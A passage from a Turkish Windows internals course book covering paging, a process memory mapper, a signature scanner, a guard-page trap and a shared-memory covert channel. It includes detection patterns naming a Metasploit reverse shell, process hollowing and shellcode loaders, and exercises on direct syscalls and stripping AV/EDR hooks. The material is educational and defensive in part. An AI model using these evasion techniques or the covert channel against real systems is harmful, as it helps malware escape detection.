- SSN, fonksiyon adı ve hook durumunu **JSON dosyasına** yaz
- Bu JSON'ı daha sonra direct syscall projelerinde kullanabileceksin
- Bonus: Farklı Windows sürümlerinden alınan JSON'ları karşılaştıran bir araç yaz

### Ödev 2: "Stealth Process Lister" (İleri)

`NtQuerySystemInformation` kullanmadan, doğrudan **direct syscall** ile process listesi al:
- `nt_system_scanner.cpp`'deki NtQuerySystemInformation çağrısını direct syscall ile yap
- ntdll'deki hiçbir fonksiyonu çağırma
- Çıktıyı normal `tasklist.exe` ile karşılaştır, hepsi eşleşmeli

### Ödev 3: "Hook Detector + Unhooker Combo" (İleri)

Tek bir araçta:
1. ntdll'deki tüm hook'ları tespit et (byte karşılaştırma)
2. Kullanıcıya sor: "Temizlensin mi? (E/H)"
3. Temizlendikten sonra tekrar tara ve "sıfır fark" doğrula
4. Hangi fonksiyonların hook'landığını ve muhtemelen hangi AV/EDR'ın hook attığını raporla

---

*Sonraki Bölüm: **Bölüm 14 — Virtual Memory & VAD: Paging Mimarisi, VAD Ağacı ve VirtualAlloc/VirtualQuery İç Mantığı***


# BÖLÜM 14: Virtual Memory & VAD — Paging Mimarisi, Sayfa Tabloları ve Bellek Manipülasyonu

**Yazar:** Berkehan Arda ÖZDEMİR (2250356014)

---

> *"Bir process 16 TB bellek kullandığını sanır. Gerçekte fiziksel RAM'de birkaç MB'ı vardır. Bu illüzyonu yaratan mekanizma, sanal bellek sistemidir."*

---

## 14.0 — Bu Bölümde Ne Öğreneceksin?

Sanal bellek, modern işletim sistemlerinin en temel mekanizmasıdır. Her process kendi özel adres uzayına sahipmiş gibi çalışır — ama aslında fiziksel RAM paylaşılır, disk de "taşma havuzu" olarak kullanılır. Bu bölümde:

- x86-64 sayfa tablosu hiyerarşisini (PML4 → PDPT → PD → PT) anlayacaksın
- VirtualAlloc/VirtualQuery'nin kernel'de gerçekte ne yaptığını göreceksin
- Bir process'in **tüm bellek haritasını** çıkaran araç yazacaksın
- **Guard page** mekanizmasıyla kendi bellek korumanı inşa edeceksin
- Bellek tarayıcı (pattern scanner) yazarak shellcode/imza tespiti yapacaksın
- Process'ler arası paylaşımlı bellek ile gizli kanal (covert channel) kuracaksın

> [!NOTE] **Modern C++ Disiplini**
> Bu bölümde raw pointer/HANDLE kullanımları eğitim amaçlıdır. Production kodunda Bölüm 8/19'daki RAII wrapper'ları kullanın.

> **Ön Koşullar:** Bölüm 2 (Veri Temsili), 4 (Stack), 9 (Mimari)

---

## 14.1 — Sanal Bellek Nedir? (Kompakt)

### 🏘️ Köylü Mantığı

Bir kütüphane düşünün. İçinde 1 milyon kitap olduğu söyleniyor. Ama raflarda sadece 10.000 kitap var. Geri kalanı depoda. Bir kitap istediğinizde, rafta yoksa depodan getirilir, az okunan bir kitap da rafa yer açmak için depoya gönderilir.

- **Sanal adres** = kütüphanenin katalog numarası (her kitabın bir numarası var)
- **Fiziksel RAM** = raflar (sınırlı alan)
- **Pagefile (disk)** = depo (yavaş ama büyük)
- **Page fault** = "bu kitap rafta yok, depodan getir" durumu

### 🔬 Sayfa Tablosu Hiyerarşisi (x86-64, 4-Level Paging)

```
48-bit sanal adres çözümleme:

Sanal Adres: 0x00007FF6A3B45678
Bit düzeni:  [47:39]   [38:30]   [29:21]   [20:12]   [11:0]
             PML4 idx  PDPT idx  PD idx    PT idx    Offset
             ────────  ────────  ────────  ────────  ──────
             0xFF      0x1FD     0x11D     0x145     0x678

CR3 (Page Map Level 4 Base)
│
├─[0xFF]→ PML4 Entry (PML4E)
│         │
│         ├─[0x1FD]→ PDPT Entry (PDPTE)
│         │          │
│         │          ├─[0x11D]→ Page Directory Entry (PDE)
│         │          │          │
│         │          │          ├─[0x145]→ Page Table Entry (PTE)
│         │          │          │          │
│         │          │          │          └→ Fiziksel Sayfa Çerçevesi (4 KB)
│         │          │          │             + Offset 0x678
│         │          │          │             = Fiziksel Adres!

Her seviye:
  - 512 giriş (9 bit index)
  - Her giriş 8 byte (64 bit)
  - Toplam: 512 × 8 = 4 KB = tam bir sayfa
```

**Page Table Entry (PTE) bit düzeni:**

| Bit | İsim | Anlam |
|-----|------|-------|
| 0 | Present (P) | 1 = sayfa fiziksel bellekte, 0 = pagefile'da veya geçersiz |
| 1 | Read/Write (R/W) | 1 = yazılabilir, 0 = salt okunur |
| 2 | User/Supervisor (U/S) | 1 = user-mode erişebilir, 0 = sadece kernel |
| 5 | Accessed (A) | CPU bu sayfayı okudu (TLB optimizasyonu) |
| 6 | Dirty (D) | Sayfaya yazıldı (pagefile'a geri yazılması gerekir) |
| 63 | Execute Disable (NX/XD) | 1 = çalıştırılamaz (DEP) |
| 12-51 | Physical Frame Number | Fiziksel sayfa adresi (4 KB hizalı) |

**CR3 Register'ı (Page Table Base Register):**

```
CR3, mevcut process'in PML4 tablosunun fiziksel adresini tutar.
Context switch sırasında kernel CR3'ü yeni process'in page table'ına günceller.

  mov cr3, <PML4_fiziksel_adres>  ; Context switch'te kernel bunu yapar

Her process farklı CR3 → farklı sayfa tablosu → farklı adres uzayı → izolasyon!

KPTI (Kernel Page Table Isolation — Meltdown mitigasyonu):
  User-mode CR3 → kernel sayfaları haritalanmamış (sızıntı engeli)
  Kernel-mode CR3 → tüm sayfalar haritalanmış
  Syscall geçişinde CR3 swap yapılır → performans maliyeti ~5%
```

**WinDbg ile Sayfa Tablosu Yürüyüşü (`!pte`):**

```
; Kernel debug modunda bir sanal adresi fiziksel adrese çözümle:

kd> !pte 0x00007FF6A3B45678

                                           VA 00007ff6a3b45678
PXE at FFFFF6FB7DBEDFF0    PPE at FFFFF6FB7DBE0FB0
PDe at FFFFF6FB7C1F6468    PTE at FFFFF6F83EC8DA28

PXE: [Valid] [PFN=0x1234] [U] [R/W] [Accessed]
PPE: [Valid] [PFN=0x5678] [U] [R/W] [Accessed]
PDE: [Valid] [PFN=0x9ABC] [U] [R/W] [Accessed]
PTE: [Valid] [PFN=0xDEF0] [U] [R/W] [Accessed] [Dirty] [NX=0]

Fiziksel adres = PFN × 0x1000 + Offset
               = 0xDEF0 × 0x1000 + 0x678
               = 0x0DEF0678

; Diğer faydalı komutlar:
!process 0 0 notepad.exe     ; Process'in EPROCESS adresini bul
.process /i /p <EPROCESS>    ; O process'in context'ine geç
!pte <sanal_adres>           ; Sayfa tablosu yürüyüşü
!pfn <PFN_numarası>          ; Fiziksel sayfa bilgisi
!pool <adres>                ; Pool allocation bilgisi
```

> [!TIP] **Performans: TLB (Translation Lookaside Buffer)**
> CPU her bellek erişiminde 4 seviye tablo yürüyüşü yapmaz — son çözümlemeleri TLB önbelleğinde saklar. TLB miss = ~100 cycle penaltı. `CR3` değiştiğinde (context switch) TLB tamamen temizlenir — bu yüzden context switch pahalıdır.

---

## 14.2 — 🏭 Proje: Tam Process Bellek Haritası Çıkarıcı

Bu araç, hedef process'in **tüm sanal adres uzayını** tarar ve her bölge hakkında detaylı rapor üretir. Malware analizi ve forensics'in temel aracıdır:

```cpp
// memory_mapper.cpp
// Derleme: cl /EHsc /W4 /std:c++17 memory_mapper.cpp
// Kullanım: memory_mapper.exe <PID>
//
// Hedef process'in tüm sanal bellek bölgelerini tarar:
// - Commit/reserve/free bölgeler
// - İzinler (RWX)
// - Modül mapping tespiti
// - Şüpheli bölge analizi (RWX, unbacked executable)

#include <Windows.h>
#include <Psapi.h>
#include <iostream>
#include <iomanip>
#include <string>
#include <vector>
#include <map>
#include <fstream>

#pragma comment(lib, "psapi.lib")

struct MemRegion {
    uintptr_t base;
    SIZE_T size;
    DWORD state;
    DWORD protect;
    DWORD type;
    std::string moduleName;
    bool suspicious;
    std::string suspectReason;
};

const char* ProtectToStr(DWORD p) {
    switch (p & 0xFF) {
        case PAGE_NOACCESS:          return "---";
        case PAGE_READONLY:          return "R--";
        case PAGE_READWRITE:         return "RW-";
        case PAGE_WRITECOPY:         return "RC-";
        case PAGE_EXECUTE:           return "--X";
        case PAGE_EXECUTE_READ:      return "R-X";
        case PAGE_EXECUTE_READWRITE: return "RWX";
        case PAGE_EXECUTE_WRITECOPY: return "RCX";
        default:                     return "???";
    }
}

const char* TypeToStr(DWORD t) {
    switch (t) {
        case MEM_IMAGE:   return "IMAGE";
        case MEM_MAPPED:  return "MAPPED";
        case MEM_PRIVATE: return "PRIVATE";
        default:          return "???";
    }
}

const char* StateToStr(DWORD s) {
    switch (s) {
        case MEM_COMMIT:  return "COMMIT";
        case MEM_RESERVE: return "RESERV";
        case MEM_FREE:    return "FREE";
        default:          return "???";
    }
}

// Adresin hangi modülde olduğunu bul
std::string GetModuleForAddress(HANDLE hProcess, uintptr_t addr,
                                 const std::map<uintptr_t, std::string>& modules) {
    for (auto& [base, name] : modules) {
        MODULEINFO mi{};
        HMODULE hMod = reinterpret_cast<HMODULE>(base);
        if (GetModuleInformation(hProcess, hMod, &mi, sizeof(mi))) {
            uintptr_t end = base + mi.SizeOfImage;
            if (addr >= base && addr < end) return name;
        }
    }
    return "";
}

int main(int argc, char* argv[]) {
    DWORD pid = (argc > 1) ? std::stoul(argv[1]) : GetCurrentProcessId();
    
    std::cout << "=== Process Bellek Haritasi ===" << std::endl;
    std::cout << "PID: " << pid << "\n" << std::endl;
    
    HANDLE hProcess = OpenProcess(
        PROCESS_QUERY_INFORMATION | PROCESS_VM_READ, FALSE, pid
    );
    if (!hProcess) {
        std::cerr << "OpenProcess basarisiz!" << std::endl;
        return 1;
    }
    
    // Modül bilgilerini topla
    std::map<uintptr_t, std::string> moduleMap;
    HMODULE mods[1024];
    DWORD needed;
    if (EnumProcessModules(hProcess, mods, sizeof(mods), &needed)) {
        for (DWORD i = 0; i < needed / sizeof(HMODULE); i++) {
            char name[MAX_PATH];
            GetModuleBaseNameA(hProcess, mods[i], name, MAX_PATH);
            moduleMap[reinterpret_cast<uintptr_t>(mods[i])] = name;
        }
    }
    
    // Tüm bellek bölgelerini tara
    std::vector<MemRegion> regions;
    MEMORY_BASIC_INFORMATION mbi{};
    uintptr_t addr = 0;
    
    SIZE_T totalCommit = 0, totalReserve = 0;
    int suspiciousCount = 0;
    
    while (VirtualQueryEx(hProcess, reinterpret_cast<LPCVOID>(addr), 
                           &mbi, sizeof(mbi))) {
        if (mbi.State != MEM_FREE) {
            MemRegion r;
            r.base = reinterpret_cast<uintptr_t>(mbi.BaseAddress);
            r.size = mbi.RegionSize;
            r.state = mbi.State;
            r.protect = mbi.Protect;
            r.type = mbi.Type;
            r.suspicious = false;
            r.moduleName = GetModuleForAddress(hProcess, r.base, moduleMap);
            
            if (mbi.State == MEM_COMMIT) {
                totalCommit += mbi.RegionSize;
                
                // ── Şüpheli bölge tespiti ──
                
                // 1. RWX bellek — en şüpheli durum
                if ((mbi.Protect & PAGE_EXECUTE_READWRITE) || 
                    (mbi.Protect & PAGE_EXECUTE_WRITECOPY)) {
                    r.suspicious = true;
                    r.suspectReason = "RWX BELLEK";
                    suspiciousCount++;
                }
                
                // 2. Executable PRIVATE bellek (modüle ait değil)
                // Normal programlarda çalıştırılabilir kod IMAGE tipinde olur
                if (mbi.Type == MEM_PRIVATE && 
                    (mbi.Protect & PAGE_EXECUTE_READ ||
                     mbi.Protect & PAGE_EXECUTE_READWRITE)) {
                    r.suspicious = true;
                    r.suspectReason = "EXEC PRIVATE (unbacked)";
                    suspiciousCount++;
                }
                
                // 3. IMAGE bölgesi ama modül listesinde yok
                if (mbi.Type == MEM_IMAGE && r.moduleName.empty()) {
                    r.suspicious = true;
                    r.suspectReason = "PHANTOM IMAGE (manual map?)";
                    suspiciousCount++;
                }
            }
            
            if (mbi.State == MEM_RESERVE) totalReserve += mbi.RegionSize;
            
            regions.push_back(r);
        }
        
        addr = reinterpret_cast<uintptr_t>(mbi.BaseAddress) + mbi.RegionSize;
        if (addr == 0) break; // overflow koruması
    }
    
    // Çıktı
    std::cout << std::left
              << std::setw(18) << "ADRES"
              << std::setw(12) << "BOYUT"
              << std::setw(8) << "DURUM"
              << std::setw(6) << "IZIN"
              << std::setw(10) << "TIP"
              << std::setw(25) << "MODUL"
              << "NOT" << std::endl;
    std::cout << std::string(90, '-') << std::endl;
    
    for (const auto& r : regions) {
        if (r.state == MEM_RESERVE && !r.suspicious) continue; // Reserve'leri atla
        
        std::cout << "0x" << std::hex << std::setw(16) << std::setfill('0') << r.base
                  << std::setfill(' ')
                  << std::dec << std::setw(12) << r.size
                  << std::setw(8) << StateToStr(r.state)
                  << std::setw(6) << ProtectToStr(r.protect)
                  << std::setw(10) << TypeToStr(r.type)
                  << std::setw(25) << (r.moduleName.empty() ? "-" : r.moduleName);
        
        if (r.suspicious) {
            std::cout << " ⚠ " << r.suspectReason;
        }
        std::cout << std::endl;
    }
    
    std::cout << "\n--- Ozet ---" << std::endl;
    std::cout << "Commit   : " << std::dec << (totalCommit / 1024) << " KB" << std::endl;
    std::cout << "Reserve  : " << (totalReserve / 1024 / 1024) << " MB" << std::endl;
    std::cout << "Bolge    : " << regions.size() << std::endl;
    std::cout << "Suphe    : " << suspiciousCount << std::endl;
    
    CloseHandle(hProcess);
    return 0;
}
```

---

## 14.3 — 🏭 Proje: Pattern Scanner — Bellekte İmza/Shellcode Tarayıcı

AV motorlarının temel çalışma prensibi: bellekte bilinen kötü amaçlı byte dizilerini (signature) aramak. Bu projeyle kendi mini AV tarayıcımızı yazıyoruz:

```cpp
// pattern_scanner.cpp
// Derleme: cl /EHsc /W4 /std:c++17 pattern_scanner.cpp
// Kullanım: pattern_scanner.exe <PID>
//
// Hedef process'in belleğinde bilinen shellcode/exploit
// imzalarını (signature) arar. Mini AV motoru.

#include <Windows.h>
#include <iostream>
#include <vector>
#include <string>
#include <iomanip>

// ── İmza formatı: byte dizisi + maske ──
// 'x' = bu byte'ı kontrol et
// '?' = bu byte'ı atla (wildcard)
struct Signature {
    const char* name;
    const char* category;
    std::vector<uint8_t> bytes;
    std::string mask;
};

// Bilinen shellcode ve exploit imzaları
std::vector<Signature> GetSignatures() {
    return {
        {
            "x64 Syscall Stub (mov r10,rcx; mov eax,XXX; syscall)",
            "SYSCALL_STUB",
            {0x4C, 0x8B, 0xD1, 0xB8, 0x00, 0x00, 0x00, 0x00, 0x0F, 0x05, 0xC3},
            "xxxx????xxx"
        },
        {
            "NtAllocateVirtualMemory Direct Syscall",
            "DIRECT_SYSCALL",
            {0x4C, 0x8B, 0xD1, 0xB8, 0x18, 0x00, 0x00, 0x00, 0x0F, 0x05},
            "xxxxxxxxxx"
        },
        {
            "Metasploit Reverse Shell (ws2_32 init)",
            "SHELLCODE",
            {0x6A, 0x00, 0x6A, 0x01, 0x6A, 0x02, 0xFF, 0xD5},
            "xxxxxxxx"
        },
        {
            "Process Hollowing (NtUnmapViewOfSection setup)",
            "EVASION",
            {0x48, 0x89, 0xC1, 0x48, 0xC7, 0xC2, 0x00, 0x00, 0x00, 0x00},
            "xxxxxx????"
        },
        {
            "Stack Pivot (xchg rax,rsp; ret)",
            "ROP_GADGET",
            {0x48, 0x94, 0xC3},
            "xxx"
        },
        {
            "VirtualAlloc + memcpy pattern (shellcode loader)",
            "LOADER",
            {0xFF, 0x15, 0x00, 0x00, 0x00, 0x00, 0x48, 0x89, 0xC3},
            "xx????xxx"
        }
    };
}

// ── Bellekte pattern ara (wildcard destekli) ──
std::vector<uintptr_t> ScanForPattern(const uint8_t* buffer, size_t bufSize,
                                       uintptr_t baseAddr,
                                       const Signature& sig) {
    std::vector<uintptr_t> hits;
    size_t patLen = sig.bytes.size();
    
    if (bufSize < patLen) return hits;
    
    for (size_t i = 0; i <= bufSize - patLen; i++) {
        bool match = true;
        for (size_t j = 0; j < patLen; j++) {
            if (sig.mask[j] == 'x' && buffer[i + j] != sig.bytes[j]) {
                match = false;
                break;
            }
            // mask[j] == '?' → wildcard, her byte eşleşir
        }
        if (match) {
            hits.push_back(baseAddr + i);
        }
    }
    return hits;
}

int main(int argc, char* argv[]) {
    DWORD pid = (argc > 1) ? std::stoul(argv[1]) : GetCurrentProcessId();
    
    std::cout << "=== Pattern Scanner (Mini AV) ===" << std::endl;
    std::cout << "Hedef PID: " << pid << "\n" << std::endl;
    
    HANDLE hProcess = OpenProcess(
        PROCESS_QUERY_INFORMATION | PROCESS_VM_READ, FALSE, pid
    );
    if (!hProcess) {
        std::cerr << "OpenProcess basarisiz!" << std::endl;
        return 1;
    }
    
    auto signatures = GetSignatures();
    std::cout << "[*] " << signatures.size() << " imza yuklendi." << std::endl;
    std::cout << "[*] Bellek taraniyor...\n" << std::endl;
    
    SYSTEM_INFO si{};
    GetSystemInfo(&si);
    uintptr_t addr = reinterpret_cast<uintptr_t>(si.lpMinimumApplicationAddress);
    uintptr_t maxAddr = reinterpret_cast<uintptr_t>(si.lpMaximumApplicationAddress);
    
    MEMORY_BASIC_INFORMATION mbi{};
    int totalHits = 0;
    SIZE_T totalScanned = 0;
    
    while (addr < maxAddr) {
        if (VirtualQueryEx(hProcess, reinterpret_cast<LPCVOID>(addr),
                           &mbi, sizeof(mbi)) == 0) {
            addr += 4096;
            continue;
        }
        
        // Sadece commit edilmiş, okunabilir belleği tara
        if (mbi.State == MEM_COMMIT && mbi.Protect != PAGE_NOACCESS &&
            !(mbi.Protect & PAGE_GUARD)) {
            
            std::vector<uint8_t> buffer(mbi.RegionSize);
            SIZE_T bytesRead = 0;
            
            if (ReadProcessMemory(hProcess, mbi.BaseAddress, 
                                   buffer.data(), mbi.RegionSize, &bytesRead)) {
                totalScanned += bytesRead;
                
                uintptr_t regionBase = reinterpret_cast<uintptr_t>(mbi.BaseAddress);
                
                for (const auto& sig : signatures) {
                    auto hits = ScanForPattern(buffer.data(), bytesRead, 
                                                regionBase, sig);
                    for (auto hitAddr : hits) {
                        const char* type = TypeToStr(mbi.Type);
                        
                        std::cout << "  [TESPIT] " << sig.name << std::endl;
                        std::cout << "           Adres    : 0x" << std::hex << hitAddr 
                                  << std::endl;
                        std::cout << "           Kategori : " << sig.category << std::endl;
                        std::cout << "           Bolge    : " << type << " " 
                                  << ProtectToStr(mbi.Protect) << std::endl;
                        
                        // Bulunan byte'ları göster
                        std::cout << "           Bytes    : ";
                        SIZE_T offset = hitAddr - regionBase;
                        for (size_t b = 0; b < sig.bytes.size() && b < 16; b++) {
                            std::cout << std::hex << std::setw(2) 
                                      << std::setfill('0')
                                      << static_cast<int>(buffer[offset + b]) << " ";
                        }
                        std::cout << std::setfill(' ') << "\n" << std::endl;
                        
                        totalHits++;
                    }
                }
            }
        }
        
        addr = reinterpret_cast<uintptr_t>(mbi.BaseAddress) + mbi.RegionSize;
    }
    
    std::cout << "--- Tarama Sonucu ---" << std::endl;
    std::cout << "Taranan  : " << std::dec << (totalScanned / 1024 / 1024) 
              << " MB" << std::endl;
    std::cout << "Tespit   : " << totalHits << " hit" << std::endl;
    
    CloseHandle(hProcess);
    return 0;
}

// Yardımcı fonksiyonlar (yukarıda kullanılan)
const char* ProtectToStr(DWORD p) {
    switch (p & 0xFF) {
        case PAGE_READONLY:          return "R--";
        case PAGE_READWRITE:         return "RW-";
        case PAGE_EXECUTE_READ:      return "R-X";
        case PAGE_EXECUTE_READWRITE: return "RWX";
        default:                     return "???";
    }
}
const char* TypeToStr(DWORD t) {
    switch (t) {
        case MEM_IMAGE:   return "IMAGE";
        case MEM_MAPPED:  return "MAPPED";
        case MEM_PRIVATE: return "PRIVATE";
        default:          return "???";
    }
}
```

---

## 14.4 — 🏭 Proje: Guard Page ile Bellek Erişim Tuzağı

Guard page, bir sayfaya ilk erişimde `STATUS_GUARD_PAGE_VIOLATION` exception'ı fırlatır. Bu mekanizmayla:
- Stack büyümesi kontrol edilir (stack guard page)
- Belirli bellek bölgelerine erişimi izleyebilirsiniz (memory breakpoint)
- Anti-debug tuzaklar kurulabilir

```cpp
// guard_page_trap.cpp
// Derleme: cl /EHsc /W4 guard_page_trap.cpp
//
// Guard page mekanizması ile bellek erişim tuzağı kur.
// Bu teknik:
// - Debugger'ların hardware breakpoint muadili
// - Anti-tamper mekanizması
// - Stack overflow koruması
// olarak kullanılır.

#include <Windows.h>
#include <iostream>
#include <cstring>

// Guard page violation handler
// Structured Exception Handling (SEH) ile exception'ı yakalıyoruz
LONG CALLBACK GuardPageHandler(EXCEPTION_POINTERS* ep) {
    if (ep->ExceptionRecord->ExceptionCode == STATUS_GUARD_PAGE_VIOLATION) {
        uintptr_t accessAddr = ep->ExceptionRecord->ExceptionInformation[1];
        bool wasWrite = ep->ExceptionRecord->ExceptionInformation[0] == 1;
        
        std::cout << "\n  [TUZAK TETIKLENDI!]" << std::endl;
        std::cout << "  Erisim adresi : 0x" << std::hex << accessAddr << std::endl;
        std::cout << "  Erisim tipi   : " << (wasWrite ? "YAZMA" : "OKUMA") << std::endl;
        std::cout << "  RIP           : 0x" << std::hex 
                  << ep->ContextRecord->Rip << std::endl;
        
        // EXCEPTION_CONTINUE_EXECUTION: exception'ı yut ve devam et
        // Guard page bir kez tetiklendikten sonra otomatik kaldırılır
        return EXCEPTION_CONTINUE_EXECUTION;
    }
    return EXCEPTION_CONTINUE_SEARCH;
}

int main() {
    std::cout << "=== Guard Page Bellek Tuzagi ===" << std::endl;
    
    // Vectored Exception Handler kaydet (SEH'den önce çalışır)
    AddVectoredExceptionHandler(1, GuardPageHandler);
    
    // ── 1. Normal bellek ayır ──
    void* mem = VirtualAlloc(nullptr, 4096, MEM_COMMIT | MEM_RESERVE, 
                              PAGE_READWRITE);
    std::cout << "[+] Bellek ayrildi: 0x" << std::hex << mem << std::endl;
    
    // Veri yaz (normal erişim, guard yok)
    const char* secret = "GİZLİ VERİ: Bu alanı izliyorum!";
    memcpy(mem, secret, strlen(secret) + 1);
    std::cout << "[+] Veri yazildi: " << static_cast<char*>(mem) << std::endl;
    
    // ── 2. Guard page'i aktifleştir ──
    DWORD oldProt;
    VirtualProtect(mem, 4096, PAGE_READWRITE | PAGE_GUARD, &oldProt);
    std::cout << "\n[*] PAGE_GUARD aktif! Bundan sonraki erisim tuzagi tetikleyecek." 
              << std::endl;
    
    // ── 3. Belleğe eriş — TUZAK TETİKLENECEK! ──
    std::cout << "\n[*] Bellek okunuyor (tuzak tetiklenmeli)..." << std::endl;
    char readBack[64];
    memcpy(readBack, mem, 32); // Bu erişim guard page violation tetikler
    
    std::cout << "  Okunan veri: " << readBack << std::endl;
    
    // ── 4. Guard page tek seferlik — tekrar set et ──
    // Guard page bir kez tetiklendikten sonra kalkar
    // Sürekli izleme için handler içinde tekrar set etmek gerekir
    VirtualProtect(mem, 4096, PAGE_READWRITE | PAGE_GUARD, &oldProt);
    
    std::cout << "\n[*] Guard tekrar set edildi. Yazma testi..." << std::endl;
    static_cast<char*>(mem)[0] = 'X'; // Yazma erişimi — tekrar tetiklenecek
    
    std::cout << "\n[+] Demo tamamlandi." << std::endl;
    
    // ── Anti-tamper kullanım senaryosu ──
    std::cout << "\n--- Anti-Tamper Senaryosu ---" << std::endl;
    std::cout << "Kodunuzun .text section'ina guard page koyarsaniz," << std::endl;
    std::cout << "birisi kodu modifiye etmeye calistiginda (hook atma)," << std::endl;
    std::cout << "exception handler tetiklenir ve mudahaleyi algilarsiniz." << std::endl;
    
    VirtualFree(mem, 0, MEM_RELEASE);
    RemoveVectoredExceptionHandler(GuardPageHandler);
    
    return 0;
}
```

---

## 14.5 — 🏭 Proje: IPC Covert Channel — Paylaşımlı Bellek ile Gizli Haberleşme

İki process arasında **dosya veya ağ kullanmadan**, paylaşımlı bellek (shared memory) ile haberleşen bir sistem:

```cpp
// === SUNUCU TARAFI ===
// covert_server.cpp  
// Derleme: cl /EHsc /W4 covert_server.cpp

#include <Windows.h>
#include <iostream>
#include <cstring>

struct SharedData {
    volatile LONG lock;        // SpinLock (InterlockedExchange ile)
    volatile LONG messageReady; // 1 = yeni mesaj var
    char message[4096];         // Mesaj alanı
    DWORD senderPid;
};

int main() {
    std::cout << "=== Covert Channel Server ===" << std::endl;
    std::cout << "PID: " << GetCurrentProcessId() << std::endl;
    
    // ── Paylaşımlı bellek oluştur ──
    // CreateFileMapping ile fiziksel dosya olmadan bellek paylaşımı
    // PAGE_READWRITE: her iki taraf da okuyup yazabilir
    HANDLE hMap = CreateFileMappingA(
        INVALID_HANDLE_VALUE,  // Fiziksel dosya yok, pagefile-backed
        nullptr,               // Güvenlik (varsayılan)
        PAGE_READWRITE,
        0, sizeof(SharedData), // Boyut
        "Global\\CovertChannel_Demo"  // İsim (tüm oturumlardan erişilebilir)
    );
    
    if (!hMap) {
        std::cerr << "CreateFileMapping basarisiz: " << GetLastError() << std::endl;
        return 1;
    }
    
    // Belleği process'e map et
    auto* shared = reinterpret_cast<SharedData*>(
        MapViewOfFile(hMap, FILE_MAP_ALL_ACCESS, 0, 0, sizeof(SharedData))
    );
    
    if (!shared) {
        std::cerr << "MapViewOfFile basarisiz!" << std::endl;
        CloseHandle(hMap);
        return 1;
    }
    
    // Başlangıç değerleri
    memset(shared, 0, sizeof(SharedData));
    
    std::cout << "[+] Paylasimli bellek olusturuldu." << std::endl;
    std::cout << "[*] Client mesaji bekleniyor (Ctrl+C ile cikis)...\n" << std::endl;
    
    // ── Mesaj döngüsü ──
    while (true) {
        if (InterlockedCompareExchange(&shared->messageReady, 0, 1) == 1) {
            // Yeni mesaj geldi!
            std::cout << "[ALINDI] PID " << shared->senderPid 
                      << " → " << shared->message << std::endl;
            
            // Cevap yaz
            char reply[256];
            sprintf_s(reply, "Server (PID %u): Mesaj alindi, %zu byte.", 
                      GetCurrentProcessId(), strlen(shared->message));
            strcpy_s(shared->message, reply);
            shared->senderPid = GetCurrentProcessId();
            InterlockedExchange(&shared->messageReady, 2); // 2 = server cevapladı
        }
        Sleep(50); // CPU kullanımını azalt
    }
    
    UnmapViewOfFile(shared);
    CloseHandle(hMap);
    return 0;
}
```

```cpp
// === CLIENT TARAFI ===
// covert_client.cpp
// Derleme: cl /EHsc /W4 covert_client.cpp

#include <Windows.h>
#include <iostream>
#include <cstring>
#include <string>

struct SharedData {
    volatile LONG lock;
    volatile LONG messageReady;
    char message[4096];
    DWORD senderPid;
};

int main() {
    std::cout << "=== Covert Channel Client ===" << std::endl;
    std::cout << "PID: " << GetCurrentProcessId() << std::endl;
    
    // ── Sunucunun oluşturduğu paylaşımlı belleğe bağlan ──
    HANDLE hMap = OpenFileMappingA(FILE_MAP_ALL_ACCESS, FALSE, 
                                    "Global\\CovertChannel_Demo");
    if (!hMap) {
        std::cerr << "Server bulunamadi! Once server'i calistirin." << std::endl;
        return 1;
    }
    
    auto* shared = reinterpret_cast<SharedData*>(
        MapViewOfFile(hMap, FILE_MAP_ALL_ACCESS, 0, 0, sizeof(SharedData))
    );
    
    std::cout << "[+] Server'a baglanildi.\n" << std::endl;
    
    // ── Mesaj gönder ──
    while (true) {
        std::cout << "Mesaj (q=cikis): ";
        std::string input;
        std::getline(std::cin, input);
        
        if (input == "q") break;
        
        // Mesajı paylaşımlı belleğe yaz
        strcpy_s(shared->message, input.c_str());
        shared->senderPid = GetCurrentProcessId();
        InterlockedExchange(&shared->messageReady, 1); // 1 = client yazdı
        
        // Cevap bekle
        while (InterlockedCompareExchange(&shared->messageReady, 0, 2) != 2) {
            Sleep(10);
        }
        
        std::cout << "  [CEVAP] " << shared->message << "\n" << std::endl;
    }
    
    UnmapViewOfFile(shared);
    CloseHandle(hMap);
    return 0;
}
```

> **🔴 Güvenlik:** Paylaşımlı bellek, malware'ın C2 (Command & Control) haberleşmesi için kullanılabilir — ağ trafiği oluşturmaz, dosya oluşturmaz, tespit etmek zordur. Savunma: `NtQuerySection` ile sistemdeki tüm section object'leri listelenebilir.

---

## 14.6 — Bölüm Özeti

| Proje | Teknik | Sektörel Karşılık |
|-------|--------|-------------------|
| `memory_mapper.cpp` | VirtualQueryEx ile tam bellek haritası + anomali tespiti | Forensics, malware analizi |
| `pattern_scanner.cpp` | Wildcard destekli bellekte imza arama | AV/EDR tarama motoru |
| `guard_page_trap.cpp` | PAGE_GUARD ile bellek erişim izleme | Anti-tamper, memory breakpoint |
| `covert_server/client.cpp` | Paylaşımlı bellek ile IPC covert channel | Red-team C2, IPC |

---

## 📝 Bölüm Sonu Ödevi

### Ödev 1: "Memory Diff" — İki Snapshot Karşılaştır (Orta)

- Bir process'in bellek haritasının **anlık görüntüsünü** (snapshot) al ve kaydet
- 10 saniye sonra tekrar al
- İki snapshot'ı karşılaştır: yeni ayrılan, serbest bırakılan ve izinleri değişen bölgeleri raporla
- Kullanım: DLL injection anında bellek değişikliklerini yakalamak

### Ödev 2: "YARA Rule Engine Lite" (İleri)

Pattern scanner'ı genişlet:
- İmzaları `.yar` dosyasından oku (basit format: `rule_name = { HEX_BYTES }`)
- String araması da ekle (ASCII + wide/UTF-16)
- Bulunan sonuçlara `risk_score` ata (RWX + PRIVATE + syscall stub = çok yüksek)
- JSON rapor üret

### Ödev 3: "Copy-on-Write Demonstrator" (İleri)

Windows'un Copy-on-Write mekanizmasını doğrula:
- Bir DLL yükle, `.rdata` section'ının fiziksel sayfa adresini QueryWorkingSetEx ile oku
- Aynı DLL'i ikinci bir process'te yükle, aynı sayfa adresini oku → aynı olmalı (paylaşım)
- Birinci process'te o sayfaya yaz → fiziksel adres DEĞİŞMELİ (copy-on-write tetiklendi)
- Değişimi raporla

---

*Sonraki Bölüm: **Bölüm 15 — Windows Kernel Driver Geliştirme: KMDF, IRP, DriverEntry ve İlk Kernel Modülü***


# BÖLÜM 15: Windows Kernel Driver Geliştirme — WDM/KMDF, DriverEntry, IRP ve Kernel Dünyası

**Yazar:** Berkehan Arda ÖZDEMİR (2250356014)

---

